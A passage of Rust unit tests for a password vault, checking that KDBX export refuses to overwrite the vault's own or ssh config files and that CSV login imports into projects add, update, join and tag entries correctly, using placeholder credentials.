    for own in [&paths.database, &paths.keys, &ssh.join("config")] {
        assert!(matches!(
            fx.vault.export_kdbx(&s("master"), own, &ssh).unwrap_err(),
            Error::InvalidInput(_)
        ));
    }
    assert!(!ssh.join("config").exists());
    assert!(matches!(
        fx.vault
            .export_kdbx(&s("master"), Path::new("relative.kdbx"), &ssh)
            .unwrap_err(),
        Error::InvalidInput(_)
    ));
}

#[test]
fn an_import_into_a_project_puts_what_it_adds_and_updates_there() {
    use crate::vault::projects::{ProjectColor, ProjectInput};
    let mut fx = Fixture::new();
    let shop = fx
        .vault
        .add_project(&ProjectInput {
            name: "Shop".into(),
            color: ProjectColor::Teal,
        })
        .unwrap();
    let seed = fx.csv(
        "seed.csv",
        "name,url,username,password\r\nAdmin,https://shop.example,root,old\r\n",
    );
    fx.vault.import_csv(&seed, &[0]).unwrap();
    let path = fx.csv(
        "more.csv",
        "name,url,username,password\r\n\
         Admin,https://shop.example,root,new\r\n\
         Stripe,https://stripe.example,ops,pw\r\n",
    );
    let outcome = fx
        .vault
        .import_csv_into(&path, &[0, 1], Some(&shop))
        .unwrap();
    assert_eq!((outcome.added, outcome.updated), (1, 1));
    let mut logins = fx.vault.project(&shop).unwrap().logins;
    logins.sort();
    let mut expected = vec![find(&fx.vault, "Admin").id, find(&fx.vault, "Stripe").id];
    expected.sort();
    assert_eq!(logins, expected);

    // A project that's gone imports nothing.
    let before = fx.vault.entries().len();
    let other = fx.csv(
        "other.csv",
        "name,url,username,password\r\nX,https://x.example,u,p\r\n",
    );
    assert!(
        fx.vault
            .import_csv_into(&other, &[0], Some("0b6e1c52-6a3f-4c1e-9d55-1f2a3b4c5d99"))
            .is_err()
    );
    assert_eq!(fx.vault.entries().len(), before);
}

#[test]
fn an_import_into_a_project_joins_logins_the_vault_has_as_they_are() {
    use crate::vault::projects::{MAX_MEMBERS, ProjectColor, ProjectInput, ProjectMember};
    let mut fx = Fixture::new();
    let shop = fx
        .vault
        .add_project(&ProjectInput {
            name: "Shop".into(),
            color: ProjectColor::Teal,
        })
        .unwrap();
    let csv = "name,url,username,password\r\n\
               Admin,https://shop.example,root,same\r\n\
               Billing,https://billing.example/invoices,root,pw\r\n\
               Ops,https://ops.example,ops,old\r\n";
    let seed = fx.csv("seed.csv", csv);
    fx.vault.import_csv(&seed, &[0, 1, 2]).unwrap();
    let admin = find(&fx.vault, "Admin").id;
    let billing = find(&fx.vault, "Billing").id;
    // Admin is in Shop already; Billing isn't, and comes in two rows (as a
    // browser's export lists each path); Ops comes in its own row and one
    // with a new password, which updates it.
    fx.vault
        .set_project_member(&shop, &ProjectMember::Login { id: admin.clone() }, true)
        .unwrap();
    let again = fx.csv(
        "again.csv",
        "name,url,username,password\r\n\
         Admin,https://shop.example,root,same\r\n\
         Billing,https://billing.example/invoices,root,pw\r\n\
         Billing,https://billing.example/invoices,root,pw\r\n\
         Ops,https://ops.example,ops,old\r\n\
         Ops,https://ops.example,ops,new\r\n",
    );
    let outcome = fx
        .vault
        .import_csv_into(&again, &[0, 1, 2, 3, 4], Some(&shop))
        .unwrap();
    // Only Billing is new to Shop by joining alone: once, though in two rows.
    assert_eq!((outcome.added, outcome.updated, outcome.joined), (0, 1, 1));
    assert_eq!(fx.vault.entries().len(), 3);
    assert_eq!(fx.vault.project(&shop).unwrap().logins.len(), 3);

    // Billing carries the project's tag, which only the import gave it.
    let tags = fx.vault.find(&billing).unwrap().tags.clone();
    assert!(tags.contains(&"project/Shop".to_owned()), "{tags:?}");

    // A row without a password isn't the login with its title and username.
    let empty = fx.csv(
        "empty.csv",
        "name,url,username,password\r\nAdmin,,root,\r\n",
    );
    let outcome = fx.vault.import_csv_into(&empty, &[0], Some(&shop)).unwrap();
    assert_eq!((outcome.added, outcome.joined), (1, 0));

    // A project that's gone says so before the file is read, even one that
    // is gone too: told apart from a missing file.
    let missing = fx.dir.path().join("moved-away.csv");
    let gone = fx
        .vault
        .import_csv_into(&missing, &[0], Some("0b6e1c52-6a3f-4c1e-9d55-1f2a3b4c5d99"))
        .unwrap_err();
    assert!(gone.to_string().contains(CHOSEN_PROJECT_GONE), "{gone}");

    // A full project imports nothing, and says why apart from a changed file.
    fx.vault.fill_logins_for_test(&shop, MAX_MEMBERS);
    let more = fx.csv(
        "more.csv",
        "name,url,username,password\r\nNew,https://new.example,u,p\r\n",
    );
    let error = fx
        .vault
        .import_csv_into(&more, &[0], Some(&shop))
        .unwrap_err();
    assert_eq!(error.code(), crate::ErrorCode::Unsupported);
    assert!(
        error
            .to_string()
            .contains(crate::vault::projects::PROJECT_FULL)
    );
    assert_eq!(fx.vault.entries().len(), 4);
}
